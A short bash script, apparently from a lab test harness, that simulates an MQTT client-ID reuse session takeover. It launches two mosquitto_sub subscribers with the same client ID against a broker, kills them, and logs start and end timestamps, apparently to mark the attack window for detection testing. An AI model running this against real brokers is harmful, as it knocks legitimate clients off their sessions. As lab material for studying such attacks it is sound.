#!/bin/bash
# Client-ID reuse (session takeover): two subscribers connect with the same client ID.
# Usage: ./attack_clientid_reuse.sh   -- lab use only
source "$(dirname "$0")/common.sh"

echo "[CLIENTID_REUSE] start_time=$(date -Iseconds)"
mosquitto_sub -h "$BROKER" -t "test/topic" -i "hijack_client" >/dev/null 2>&1 &
PID1=$!
sleep 2
mosquitto_sub -h "$BROKER" -t "test/topic" -i "hijack_client" >/dev/null 2>&1 &
PID2=$!
sleep 5
kill "$PID1" "$PID2" >/dev/null 2>&1
echo "[CLIENTID_REUSE] end_time=$(date -Iseconds)"
